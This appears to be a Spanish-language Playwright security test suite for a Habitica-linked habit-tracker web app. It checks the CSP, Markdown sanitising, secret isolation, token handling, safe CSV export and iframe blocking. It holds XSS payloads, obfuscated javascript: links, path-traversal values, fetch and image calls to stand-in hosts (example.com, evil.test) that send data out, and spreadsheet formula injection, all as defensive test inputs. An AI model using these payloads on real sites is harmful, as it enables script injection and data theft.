"""Seguridad: política CSP, secretos de otras apps del dominio, iframe, enlaces del Markdown, textos maliciosos de Habitica en todas las vistas, token fuera de copias y CSV seguro para Excel."""
import json, os, re, sys, copy
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.dont_write_bytecode = True
import csp
src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "test_panel.py")).read()
exec(src[:src.index("with sync_playwright() as p:")])
from playwright.sync_api import sync_playwright

H = "window.__habitos"
RUTA = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "index.html")
HTML = open(RUTA, encoding="utf-8").read()

# ---------- 1. La política CSP está y cuadra con el código ----------
ok, msg = csp.comprobar(HTML)
check("CSP: huellas de los scripts al día (si falla: python3 pruebas/csp.py --fix)", ok, msg)
m = csp.META.search(HTML); pol = m.group(2) if m else ""
check("CSP: la etiqueta va antes del primer script", m and m.start() < HTML.index("<script>"))
d = dict((x.strip().split(" ", 1) + [""])[:2] for x in pol.split(";") if x.strip())
check("CSP: por defecto, nada", d.get("default-src") == "'none'", d.get("default-src"))
check("CSP: scripts solo por huella (sin unsafe-inline ni eval)", d.get("script-src", "").startswith("'sha256-") and "unsafe" not in d.get("script-src", ""), d.get("script-src"))
check("CSP: solo se conecta con Habitica y GitHub", set(d.get("connect-src", "").split()) == {"https://habitica.com", "https://api.github.com", "https://gist.githubusercontent.com"}, d.get("connect-src"))
check("CSP: imágenes solo de la app y de Habitica", set(d.get("img-src", "").split()) == {"'self'", "https://habitica-assets.s3.amazonaws.com", "https://s3.amazonaws.com/habitica-assets/"}, d.get("img-src"))
check("CSP: sin <base>, formularios ni objetos", d.get("base-uri") == "'none'" and d.get("form-action") == "'none'" and d.get("object-src") == "'none'", d)
check("sin innerHTML con datos en el código", not re.search(r"\.innerHTML\s*=(?!'&'\+name\+';')", HTML.replace("return d.innerHTML", "")), re.findall(r".{40}\.innerHTML\s*=.{40}", HTML))
check("sin manejadores en línea (onclick=…) en el HTML", not re.search(r"<[a-z][^>]*\son[a-z]+\s*=", HTML, re.I))

# Cargas útiles: si alguna se ejecuta, pone window.__pwn
JS = "window.__pwn=(window.__pwn||0)+1"
EVIL_MD = [
    f"[a](java&#9;script:{JS})", f"[a](java&#10;script:{JS})", f"[a](java&Tab;script:{JS})", f"[a](java&NewLine;script:{JS})",
    f"[a](<java&#13;script:{JS}>)", f"[a](javascript:{JS})", f"[a](JaVaScRiPt:{JS})", f"[a](&#x6A;avascript:{JS})",
    f"[a](javascript&colon;{JS})", f"[a]( javascript:{JS})", f"[a](vbscript:msgbox)", f"[a](file:///etc/passwd)",
    "[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)", "[a](data:image/png;base64,AA)",
    f"![a](java&#9;script:{JS})", f"![a](javascript:{JS})", "![a](data:image/svg+xml,<svg onload=alert(1)>)",
    f"<javascript:{JS}>", f"<java&#9;script:{JS}>", f"<img src=x onerror=\"{JS}\">", f"<script>{JS}</script>",
    f"<a href=\"javascript:{JS}\">x</a>", f"<svg onload=\"{JS}\">", f"<iframe src=\"javascript:{JS}\"></iframe>",
    f"[a][r]\n\n[r]: java&#9;script:{JS}", f"[a](java\\\tscript:{JS})", f"**[a](java&#9;script:{JS})**",
    f"`<img src=x onerror={JS}>`", f"> <img src=x onerror={JS}>", f"- [a](java&#9;script:{JS})",
    "&lt;img src=x onerror=alert(1)&gt;", "&#60;script&#62;alert(1)&#60;/script&#62;",
]
GOOD_MD = {"[a](https://habitica.com/x)": "https:", "[a](http://example.com)": "http:", "<https://example.com/a>": "https:",
           "[a](mailto:yo@example.com)": "mailto:", "visita https://habitica.com hoy": "https:", "[a](/relativo)": "http"}

def nodes_report(pg, sel):
    return pg.evaluate("""sel=>{ const out={bad:[],links:[],imgs:[]}; const ok=new Set(['http:','https:','mailto:']);
      for(const e of document.querySelectorAll(sel+' *')){
        for(const a of e.attributes){ if(/^on/i.test(a.name)) out.bad.push(e.tagName+' '+a.name); if(/^(href|src|xlink:href|action|formaction)$/i.test(a.name)&&/^\\s*(javascript|vbscript|data):/i.test(a.value.replace(/[\\x00-\\x20]/g,''))) out.bad.push(e.tagName+' '+a.name+'='+a.value.slice(0,40)); }
        if(e.tagName==='SCRIPT'&&window.__orig&&window.__orig.has(e)) continue;
        if(/^(SCRIPT|IFRAME|OBJECT|EMBED|FORM|BASE|META|LINK)$/.test(e.tagName)) out.bad.push('etiqueta '+e.tagName);
        if(e.tagName==='A'&&e.hasAttribute('href')){ out.links.push(e.protocol); if(!ok.has(e.protocol)) out.bad.push('enlace '+e.protocol+' '+e.getAttribute('href').slice(0,40)); if(e.target==='_blank'&&!/noopener/.test(e.rel)) out.bad.push('enlace sin noopener'); }
        if(e.tagName==='IMG'){ out.imgs.push(e.src); if(!/^https:\\/\\/(habitica-assets\\.s3\\.amazonaws\\.com|s3\\.amazonaws\\.com\\/habitica-assets)\\//.test(e.src)&&new URL(e.src).origin!==location.origin) out.bad.push('imagen de fuera '+e.src); }
        if(e.tagName==='use'){ const h=e.getAttribute('href')||''; if(!h.startsWith('#i-')) out.bad.push('use '+h); }
      } return out; }""", sel)

# Mundo de Habitica con textos maliciosos en todos los sitios que muestra la app
def evil_world():
    w = make_world()
    for i, t in enumerate(w["dailys"] + w["habits"] + w["todos"]):
        t["text"] = EVIL_MD[i % len(EVIL_MD)] + " " + t["text"]
        t["notes"] = "\n".join(EVIL_MD[(i + 3) % len(EVIL_MD):(i + 3) % len(EVIL_MD) + 4])
        if t.get("checklist"): t["checklist"] = [{"text": EVIL_MD[k], "completed": k % 2 == 0, "id": "c%d" % k} for k in range(4)]
    w["user"]["profile"]["name"] = f"<img src=x onerror=\"{JS}\">[yo](java&#9;script:{JS})"
    w["user"]["tags"] = [{"id": "t1", "name": f"<b onmouseover=\"{JS}\">Salud</b>"}, {"id": "t2", "name": f"[c](java&#9;script:{JS})"}]
    w["party"]["name"] = f"<svg onload=\"{JS}\">[g](java&#10;script:{JS})"
    w["party"]["quest"]["members"] = {UID: True, "m2": True}
    w["user"]["items"]["pets"]["../../../evil\"><img src=x onerror=alert(1)>"] = 5
    w["user"]["items"]["food"]["\"><svg onload=alert(1)>"] = 2
    w["user"]["items"]["gear"] = {"equipped": {"weapon": "weapon_wizard_1", "armor": "\" onerror=\"alert(1)"}, "costume": {}, "owned": {"weapon_wizard_1": True}}
    return w
EVIL_MEMBERS = [{"_id": UID, "profile": {"name": "Carlos"}, "stats": {"class": "wizard", "lvl": 18, "hp": 40}},
                {"_id": "m2", "profile": {"name": f"<img src=x onerror=\"{JS}\">Malo"}, "stats": {"class": "<b>x</b>", "lvl": 3, "hp": 10}}]
EVIL_CHAT = [{"id": "c0", "timestamp": ms(2026, 11, 10, 9), "text": "", "info": {"type": "quest_start", "quest": "vice3"}},
             {"id": "c1", "timestamp": ms(2026, 11, 12, 9), "text": f"<img src=x onerror=\"{JS}\">", "info": {"type": "boss_damage", "user": f"<img src=x onerror=\"{JS}\">Malo", "quest": "vice3", "userDamage": 12, "bossDamage": 3}},
             {"id": "c2", "timestamp": ms(2026, 11, 13, 9), "text": "", "info": {"type": "user_found_items", "user": f"[m](java&#9;script:{JS})", "quest": "vice3", "items": {"x": 2}}}]
CONTENT_EVIL = copy.deepcopy(CONTENT); CONTENT_EVIL["quests"]["vice3"]["text"] = f"<img src=x onerror=\"{JS}\">Vicio"
CONTENT_EVIL["eggs"]["Wolf"]["text"] = f"<svg onload=\"{JS}\">Lobo"

def evil_route(route):
    path = route.request.url.split("/api/v3", 1)[1]
    if route.request.method == "GET" and path.startswith("/groups/party/chat"): return route.fulfill(status=200, headers=CORS, json={"success": True, "data": EVIL_CHAT})
    if route.request.method == "GET" and path.startswith("/groups/party/members"): return route.fulfill(status=200, headers=CORS, json={"success": True, "data": EVIL_MEMBERS})
    if route.request.method == "GET" and path.startswith("/content"): return route.fulfill(status=200, headers=CORS, json={"success": True, "data": CONTENT_EVIL})
    return hab_route(route)

OUT = []
def outside(route): OUT.append(route.request.url); return route.fulfill(status=200, body="x")

# Secretos falsos de otras apps del mismo dominio (carlosmera10.github.io): Hábitos no debe leerlos nunca
VAC_PASS = "VACACIONES-contraseña-FALSA-7731"
OTHER_LS = {"vacaciones_v1_pass": VAC_PASS, "vacaciones_v1_sync": json.dumps({"token": "ghp_FALSO_VACACIONES", "pass": VAC_PASS}),
            "recetario_v1": "datos de otra app", "habitosX_trampa": VAC_PASS}
SPY = """(()=>{ const log=window.__spy={get:[],set:[],enumerate:0,idb:[],caches:[]};
  const g=Storage.prototype.getItem, s=Storage.prototype.setItem, k=Storage.prototype.key, r=Storage.prototype.removeItem;
  Storage.prototype.getItem=function(x){ log.get.push(String(x)); return g.call(this,x); };
  Storage.prototype.setItem=function(x,v){ log.set.push(String(x)); return s.call(this,x,v); };
  Storage.prototype.removeItem=function(x){ log.set.push(String(x)); return r.call(this,x); };
  Storage.prototype.key=function(i){ log.enumerate++; return k.call(this,i); };
  const o=IDBFactory.prototype.open; IDBFactory.prototype.open=function(n,...a){ log.idb.push(String(n)); return o.call(this,n,...a); };
  if(IDBFactory.prototype.databases){ const d=IDBFactory.prototype.databases; IDBFactory.prototype.databases=function(){ log.enumerate++; return d.call(this); }; }
  if(window.caches){ const ck=CacheStorage.prototype.keys, co=CacheStorage.prototype.open; CacheStorage.prototype.keys=function(){ log.enumerate++; return ck.call(this); }; CacheStorage.prototype.open=function(n){ log.caches.push(String(n)); return co.call(this,n); }; }
})()"""
GH_TOKEN = "github_pat_PRUEBA_SEGURIDAD"; GISTS = {}
def gh_route(route):
    req = route.request; path = req.url.split("api.github.com", 1)[1]; m = req.method
    hdr = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "Authorization, Content-Type, Accept", "Access-Control-Allow-Methods": "GET, POST, PATCH, OPTIONS"}
    if m == "OPTIONS": return route.fulfill(status=204, headers=hdr)
    if req.headers.get("authorization") != "Bearer " + GH_TOKEN: return route.fulfill(status=401, headers=hdr, json={})
    if m == "GET" and path.startswith("/gists?"): return route.fulfill(status=200, headers=hdr, json=[{"id": k, "created_at": "2026-11-17T10:00:00Z", "files": {"habitos-sync.json": {}}} for k in GISTS])
    mm = re.match(r"^/gists/([^/?]+)$", path)
    if mm and m == "GET": return route.fulfill(status=200, headers=hdr, json={"id": mm.group(1), "files": {"habitos-sync.json": {"content": GISTS[mm.group(1)], "truncated": False}}})
    if mm and m == "PATCH": GISTS[mm.group(1)] = json.loads(req.post_data)["files"]["habitos-sync.json"]["content"]; return route.fulfill(status=200, headers=hdr, json={"id": mm.group(1)})
    if path == "/gists" and m == "POST": GISTS["g1"] = json.loads(req.post_data)["files"]["habitos-sync.json"]["content"]; return route.fulfill(status=201, headers=hdr, json={"id": "g1"})
    return route.fulfill(status=404, headers=hdr, json={})

VIEWS = ["today", "character", "quest", "stable", "calendar", "stats", "tables", "settings", "help"]
WATCH = """(()=>{ window.__csp=[]; document.addEventListener('DOMContentLoaded',()=>{ window.__orig=new Set(document.scripts); }); document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+(e.blockedURI||'')));
  const nope=k=>{ window.__dlg=(window.__dlg||0)+1; return k; }; })()"""

with sync_playwright() as p:
    b = p.chromium.launch(executable_path=os.environ.get("CHROME", "/usr/bin/google-chrome"), args=["--no-sandbox"])
    def new(mobile=False, route=hab_route):
        kw = dict(timezone_id="Europe/Madrid", locale="es-ES")
        if mobile: kw.update(viewport={"width": 390, "height": 844}, has_touch=True, is_mobile=True, device_scale_factor=2)
        else: kw.update(viewport={"width": 1440, "height": 900})
        ctx = b.new_context(**kw, accept_downloads=True)
        ctx.route("https://habitica.com/**", route); ctx.route("https://habitica-assets.s3.amazonaws.com/**", asset_route)
        ctx.route("https://s3.amazonaws.com/**", asset_route); ctx.route("https://example.com/**", outside); ctx.route("https://evil.test/**", outside)
        ctx.add_init_script(WATCH)
        pg = ctx.new_page(); pg.clock.set_fixed_time(dt.datetime.fromtimestamp(W["now"] / 1000, UTC))
        pg.errs = []; pg.on("pageerror", lambda e: pg.errs.append(str(e)))
        pg.dialogs = []; pg.on("dialog", lambda dl: (pg.dialogs.append(dl.message), dl.dismiss()))
        pg.goto(URL); pg.wait_for_function("() => (window.__habitos && window.__habitos.state)")
        return ctx, pg
    def connect(pg):
        pg.evaluate(f"()=>{{ localStorage.setItem('habitos_v1_hab',JSON.stringify({{userId:{json.dumps(UID)},token:{json.dumps(TOK)},lastPull:''}})); }}")
        pg.reload(); pg.wait_for_function("() => (window.__habitos && window.__habitos.state)")
        return pg.evaluate(f"""async()=>{{ const H={H}; for(let i=0;i<200&&H.habRt.busy;i++) await new Promise(r=>setTimeout(r,50));
            const r=await H.habSync({{force:true}}); for(let i=0;i<200&&H.habRt.busy;i++) await new Promise(r=>setTimeout(r,50)); return {{ok:r.ok,err:r.err?String(r.err.message):null}}; }}""")
    def view(pg, v):
        pg.evaluate(f"v=>{{ const u=JSON.parse(localStorage.getItem('habitos_v1_ui')||'{{}}'); u.view=v; localStorage.setItem('habitos_v1_ui',JSON.stringify(u)); }}", v)
        pg.reload(); pg.wait_for_function("() => (window.__habitos && window.__habitos.state)"); pg.wait_for_timeout(400)

    # ---------- 2. Markdown: enlaces peligrosos fuera, los buenos se quedan ----------
    ctx, pg = new()
    pg.evaluate("""list=>{ const d=document.createElement('div'); d.id='mdt'; for(const s of list){ const p=document.createElement('p'); p.innerHTML=window.__habitos.mdHTML(s); d.append(p); } document.body.append(d); }""", EVIL_MD)
    r = nodes_report(pg, "#mdt")
    check("Markdown: ningún enlace, imagen ni atributo peligroso", not r["bad"], r["bad"])
    pg.evaluate("()=>{ for(const a of document.querySelectorAll('#mdt a')) a.click(); }"); pg.wait_for_timeout(300)
    check("Markdown: pulsar los enlaces no ejecuta nada", pg.evaluate("window.__pwn") is None)
    for s, proto in GOOD_MD.items():
        prot = pg.evaluate("""s=>{ const d=document.createElement('div'); d.innerHTML=window.__habitos.mdHTML(s); const a=d.querySelector('a'); return a?[a.protocol,a.target,a.rel]:null; }""", s)
        check(f"Markdown: enlace correcto se mantiene: {s}", prot and prot[0].startswith(proto) and prot[1] == "_blank" and "noopener" in prot[2], prot)
    r2 = pg.evaluate("""list=>list.map(s=>{ const t=window.__habitos.mdPlain(s); return t; })""", EVIL_MD)
    check("mdPlain devuelve texto (sin etiquetas interpretadas)", all(isinstance(x, str) for x in r2))
    check("sin violaciones de CSP en uso normal", pg.evaluate("window.__csp") == [], pg.evaluate("window.__csp"))

    # ---------- 3. La CSP para lo que se colara ----------
    pg.evaluate(f"""()=>{{ const d=document.createElement('div'); d.innerHTML='<img src=x onerror="{JS}"><svg><a href="javascript:{JS}"><text>x</text></a></svg>'; document.body.append(d);
        const s=document.createElement('script'); s.textContent='{JS}'; document.body.append(s); }}""")
    pg.wait_for_timeout(300)
    check("CSP: un <img onerror> o un <script> inyectados no se ejecutan", pg.evaluate("window.__pwn") is None, pg.evaluate("window.__pwn"))
    pg.evaluate("()=>{ const a=document.createElement('a'); a.href='javascript:window.__pwn=1'; document.body.append(a); a.click(); }"); pg.wait_for_timeout(300)
    check("CSP: un enlace javascript: no se ejecuta", pg.evaluate("window.__pwn") is None)
    res = pg.evaluate("""async()=>{ try{ await fetch('https://example.com/robado?t=1'); return 'enviado'; }catch(e){ return 'bloqueado'; } }""")
    check("CSP: no se pueden enviar datos a otra web con fetch", res == "bloqueado" and not OUT, (res, OUT))
    pg.evaluate("()=>{ const i=new Image(); i.src='https://evil.test/robado.png?t=1'; document.body.append(i); }"); pg.wait_for_timeout(500)
    check("CSP: ni con una imagen", not OUT, OUT)
    check("CSP: las violaciones quedan registradas", len(pg.evaluate("window.__csp")) >= 3, pg.evaluate("window.__csp"))
    ctx.close()

    # ---------- 4. Habitica con textos maliciosos: todas las vistas, PC y móvil ----------
    W.clear(); W.update(evil_world()); CALLS.clear(); OUT.clear()
    for mobile in (False, True):
        tag = "móvil" if mobile else "PC"
        ctx, pg = new(mobile, evil_route)
        res = connect(pg)
        check(f"{tag}: importa el Habitica malicioso", res["ok"], res)
        allbad = []; seen_links = 0; texts = []
        for v in VIEWS:
            view(pg, v)
            rr = nodes_report(pg, "body"); allbad += [v + ": " + x for x in rr["bad"]]; seen_links += len(rr["links"]); texts.append(pg.evaluate("document.body.innerText"))
            for det in pg.query_selector_all("details:not([open]) > summary")[:12]:
                try: det.click(timeout=1500)
                except Exception: pass
            rr = nodes_report(pg, "body"); allbad += [v + " (abierto): " + x for x in rr["bad"]]
            for el_ in pg.query_selector_all("[data-tip]")[:15]:
                try: el_.hover(timeout=800, force=True)
                except Exception: pass
            pg.screenshot(path=f"{SHOTS}/seguridad_{v}{'_movil' if mobile else ''}.png")
        # Un día del calendario y la ficha de una tarea con notas maliciosas
        view(pg, "calendar")
        cell = pg.query_selector(".cal button:not([disabled])")
        if cell: cell.click(); pg.wait_for_timeout(300); rr = nodes_report(pg, "body"); allbad += ["día: " + x for x in rr["bad"]]
        check(f"{tag}: ningún elemento peligroso en ninguna vista", not allbad, allbad[:8])
        check(f"{tag}: nada se ha ejecutado", pg.evaluate("window.__pwn") is None, pg.evaluate("window.__pwn"))
        check(f"{tag}: sin avisos del navegador (alert)", not pg.dialogs, pg.dialogs)
        check(f"{tag}: sin violaciones de CSP", pg.evaluate("window.__csp") == [], pg.evaluate("window.__csp")[:6])
        check(f"{tag}: sin errores de JavaScript", not pg.errs, pg.errs[:3])
        check(f"{tag}: nada sale a webs ajenas", not OUT, OUT)
        check(f"{tag}: los textos maliciosos se ven como texto, sin interpretar", "onerror=" in texts[0] and any("Malo" in t for t in texts), [t[:200] for t in texts[:3]])
        if not mobile:
            # ---------- 5. El token nunca sale en copias ni en lo guardado ----------
            exp = pg.evaluate(f"JSON.stringify({H}.exportData())")
            check("token fuera de la copia exportada", TOK not in exp and "x-api-key" not in exp)
            check("token fuera del estado guardado", TOK not in pg.evaluate(f"JSON.stringify({H}.state)"))
            idb = pg.evaluate("""()=>new Promise(res=>{ const r=indexedDB.open('habitos_v1'); r.onsuccess=()=>{ try{ const db=r.result, tx=db.transaction(db.objectStoreNames,'readonly'), out=[]; for(const n of db.objectStoreNames){ const q=tx.objectStore(n).getAll(); q.onsuccess=()=>out.push(JSON.stringify(q.result)); } tx.oncomplete=()=>res(out.join('')); }catch(e){ res('ERR '+e); } }; r.onerror=()=>res(''); })""")
            check("token fuera de IndexedDB", TOK not in idb and not idb.startswith("ERR"), idb[:80])
            ls = pg.evaluate("Object.keys(localStorage).filter(k=>k!=='habitos_v1_hab'&&(localStorage.getItem(k)||'').includes(%s))" % json.dumps(TOK))
            check("token solo en habitos_v1_hab", ls == [], ls)
            check("token: solo viaja a habitica.com", all(c[0] in ("GET", "OPTIONS") for c in CALLS) and not posts(), posts())
        ctx.close()

    # ---------- 6. CSV: los textos que parecen fórmulas no se ejecutan en Excel ----------
    W.clear(); W.update(make_world())
    ctx, pg = new()
    st = {"habits": [{"id": "x1", "name": "=HYPERLINK(\"https://evil.test\",\"pulsa\")", "kind": "check", "startDate": "2026-11-01", "schedule": {"type": "daily"}},
                     {"id": "x2", "name": "+SUMA(1;2)", "kind": "check", "startDate": "2026-11-01", "schedule": {"type": "daily"}},
                     {"id": "x3", "name": "Normal", "kind": "check", "startDate": "2026-11-01", "schedule": {"type": "daily"}}],
          "logs": [{"habitId": "x1", "date": "2026-11-10", "note": "@SUM(A1)"}, {"habitId": "x3", "date": "2026-11-11", "note": "-2+3"}, {"habitId": "x3", "date": "2026-11-12", "note": "texto normal"}],
          "moods": []}
    pg.evaluate(f"async s=>{{ await {H}.setState(s); }}", st)
    rows = []
    for tb in ("resumen", "registros"):
        pg.evaluate(f"t=>{{ const u=JSON.parse(localStorage.getItem('habitos_v1_ui')||'{{}}'); u.view='tables'; u.table=t; localStorage.setItem('habitos_v1_ui',JSON.stringify(u)); }}", tb)
        pg.reload(); pg.wait_for_function("() => (window.__habitos && window.__habitos.state)"); pg.wait_for_timeout(300)
        with pg.expect_download() as dl: pg.get_by_role("button", name="Exportar CSV").click()
        txt = open(dl.value.path(), encoding="utf-8-sig").read(); rows.append(txt)
    allcsv = "\n".join(rows)
    cells = [c.strip('"') for line in allcsv.splitlines() for c in line.split(";")]
    risky = [c for c in cells if re.match(r"^[=+@\t\r]", c) or (c.startswith("-") and not re.match(r"^-?\d+([.,]\d+)?$", c))]
    check("CSV: ninguna celda de texto empieza por = + - @", not risky, risky)
    check("CSV: se conserva el texto con un apóstrofo delante", "'=HYPERLINK" in allcsv and "'+SUMA" in allcsv and "'@SUM(A1)" in allcsv and "'-2+3" in allcsv, allcsv[:400])
    check("CSV: lo normal no cambia", "Normal" in allcsv and "'Normal" not in allcsv and "texto normal" in allcsv)
    check("CSV: sin violaciones de CSP", pg.evaluate("window.__csp") == [])
    ctx.close()
    # ---------- 7. Secretos falsos: token de Habitica y contraseña de «Vacaciones» ----------
    W.clear(); W.update(evil_world()); CALLS.clear(); OUT.clear(); GISTS.clear()
    ctx = b.new_context(timezone_id="Europe/Madrid", locale="es-ES", viewport={"width": 1440, "height": 900}, accept_downloads=True)
    ctx.route("https://habitica.com/**", evil_route); ctx.route("https://habitica-assets.s3.amazonaws.com/**", asset_route); ctx.route("https://s3.amazonaws.com/**", asset_route)
    ctx.route("https://api.github.com/**", gh_route); ctx.route("https://example.com/**", outside); ctx.route("https://evil.test/**", outside)
    ctx.add_init_script(WATCH); ctx.add_init_script(SPY)
    REQS = []
    ctx.on("request", lambda r: REQS.append((r.url, r.method, json.dumps(r.headers), r.post_data or "")))
    pg = ctx.new_page(); pg.clock.set_fixed_time(dt.datetime.fromtimestamp(W["now"] / 1000, UTC))
    pg.errs = []; pg.on("pageerror", lambda e: pg.errs.append(str(e)))
    pg.goto(URL); pg.wait_for_function("() => (window.__habitos && window.__habitos.state)")
    pg.evaluate("""([ls,pass])=>new Promise(res=>{ for(const [k,v] of Object.entries(ls)) localStorage.setItem(k,v);
        const r=indexedDB.open('vacaciones_v1',1); r.onupgradeneeded=()=>r.result.createObjectStore('s'); r.onsuccess=()=>{ const tx=r.result.transaction('s','readwrite'); tx.objectStore('s').put({pass},'clave'); tx.oncomplete=()=>{ r.result.close(); res(); }; }; })""", [OTHER_LS, VAC_PASS])
    pg.evaluate("()=>caches.open('vacaciones-v1').then(c=>c.put('/vacaciones/secreto',new Response('%s')))" % VAC_PASS)
    res = connect(pg)
    check("secretos: Hábitos importa con el token de Habitica falso", res["ok"], res)
    for v in VIEWS: view(pg, v)
    # sincronización con GitHub (simulado) y exportaciones
    view(pg, "settings")
    box = pg.locator("#syncBox")
    box.get_by_label("Token de GitHub").fill(GH_TOKEN); box.get_by_label("Contraseña de cifrado").fill("contraseña-de-prueba"); box.get_by_label("Repite la contraseña").fill("contraseña-de-prueba")
    box.get_by_role("button", name=re.compile("Activar sincronización")).click()
    pg.wait_for_function("() => (!document.querySelector('#syncBox [data-k=act]').disabled)", timeout=60000); pg.wait_for_timeout(300)
    check("secretos: la sincronización funciona", GISTS.get("g1"), box.inner_text()[:200])
    exp = pg.evaluate(f"JSON.stringify({H}.exportData())")
    spy = pg.evaluate("window.__spy")
    others = [k for k in spy["get"] + spy["set"] if not k.startswith("habitos_v1_")]
    check("secretos: no lee ni escribe claves de otras apps en localStorage", not others, sorted(set(others)))
    check("secretos: no recorre las claves de localStorage, IndexedDB ni la caché", spy["enumerate"] == 0, spy["enumerate"])
    check("secretos: solo abre su propia base de datos (habitos_v1)", set(spy["idb"]) <= {"habitos_v1"}, spy["idb"])
    check("secretos: solo abre su propia caché", all(c.startswith("habitos-") for c in spy["caches"]), spy["caches"])
    page_text = pg.evaluate("document.documentElement.outerHTML")
    check("secretos: la contraseña de Vacaciones no aparece en pantalla", VAC_PASS not in page_text)
    check("secretos: el token de Habitica no aparece en pantalla", TOK not in page_text)
    check("secretos: ni la contraseña de Vacaciones ni el token de Habitica en lo exportado", VAC_PASS not in exp and TOK not in exp)
    check("secretos: ni en la copia del Gist", GISTS.get("g1") and VAC_PASS not in GISTS["g1"] and TOK not in GISTS["g1"] and "contraseña-de-prueba" not in GISTS["g1"])
    leaks = [u for (u, m_, h, d) in REQS if (VAC_PASS in u + h + d) or ("ghp_FALSO_VACACIONES" in u + h + d)]
    check("secretos: la contraseña de Vacaciones no sale en ninguna petición", not leaks, leaks[:3])
    tok_where = sorted(set(re.match(r"https?://[^/]+", u).group(0) for (u, m_, h, d) in REQS if TOK in u + h + d))
    check("secretos: el token de Habitica solo viaja a habitica.com", tok_where == ["https://habitica.com"], tok_where)
    check("secretos: el token de Habitica va en la cabecera, nunca en la dirección", not [u for (u, *_ ) in REQS if TOK in u])
    gh_where = sorted(set(re.match(r"https?://[^/]+", u).group(0) for (u, m_, h, d) in REQS if GH_TOKEN in u + h + d))
    check("secretos: el token de GitHub solo viaja a api.github.com", gh_where == ["https://api.github.com"], gh_where)
    hosts = sorted(set(re.match(r"https?://[^/]+", u).group(0) for (u, *_ ) in REQS))
    check("conexiones: solo la app, Habitica (API e imágenes) y GitHub", set(hosts) <= {"http://localhost:8765", "https://habitica.com", "https://habitica-assets.s3.amazonaws.com", "https://s3.amazonaws.com", "https://api.github.com"}, hosts)
    lsdump = pg.evaluate("JSON.stringify(Object.fromEntries(Object.entries(localStorage)))")
    check("contraseña de cifrado: no queda en localStorage", "contraseña-de-prueba" not in lsdump)
    check("secretos: sin errores de JavaScript ni violaciones de CSP", not pg.errs and pg.evaluate("window.__csp") == [], (pg.errs[:2], pg.evaluate("window.__csp")[:3]))
    ctx.close()

    # ---------- 8. Dentro de otra web (iframe): ni se muestra ni arranca ----------
    b.close()   # Chrome bloquea que una web meta en un iframe otra de la red local: se abre otro sin ese bloqueo
    b = p.chromium.launch(executable_path=os.environ.get("CHROME", "/usr/bin/google-chrome"), args=["--no-sandbox", "--disable-features=LocalNetworkAccessChecks,BlockInsecurePrivateNetworkRequests"])
    ctx = b.new_context(viewport={"width": 1000, "height": 700})
    # otra «web» (otro origen: 127.0.0.1 en lugar de localhost) que mete la app en un iframe
    ctx.route("http://127.0.0.1:8765/marco.html", lambda r: r.fulfill(status=200, content_type="text/html", body=f'<!doctype html><h1>Web ajena</h1><iframe id="f" src="{URL}" width="900" height="500"></iframe>'))
    ctx.add_init_script(SPY)
    pg = ctx.new_page(); pg.goto("http://127.0.0.1:8765/marco.html"); pg.wait_for_timeout(2500)
    fr = [f for f in pg.frames if f != pg.main_frame][0]
    check("iframe: la app se ha cargado de verdad en el marco", fr.url.startswith(URL.split("?")[0]), fr.url)
    st = fr.evaluate("()=>({display:getComputedStyle(document.documentElement).display, started:!!(window.__habitos&&window.__habitos.state), hab:(window.__spy.get||[]).includes('habitos_v1_hab')})")
    check("iframe: la app no se ve dentro de otra web", st["display"] == "none", st)
    check("iframe: la app no arranca ni lee el token", not st["started"] and not st["hab"], st)
    pg.screenshot(path=f"{SHOTS}/seguridad_iframe.png")
    ctx.close()
    b.close()

for ok, n, i in results: print(("OK   " if ok else "FALLO") + " " + n + ("" if ok else "  " + str(i)[:400]))
print(f"{sum(1 for r in results if r[0])}/{len(results)} correctas")
